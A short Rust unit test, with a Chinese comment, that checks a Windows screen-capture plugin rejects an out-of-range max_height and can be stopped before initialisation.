    /// 采集插件 20/21/22 控制链路：拒绝越界参数，停止路径不要求先初始化。
    #[cfg(windows)]
    #[test]
    fn screen_capture_pilot_control_paths() {
        ensure_screen_capture_plugin().expect("screen-capture plugin load");
        let invalid =
            screen_capture_init(0, 9999, 0, 60).expect_err("oversized max_height must be rejected");
        assert!(invalid.contains("out of range"), "{invalid}");
        screen_capture_stop().expect("stop before init must succeed");
        shutdown_all();
    }
}
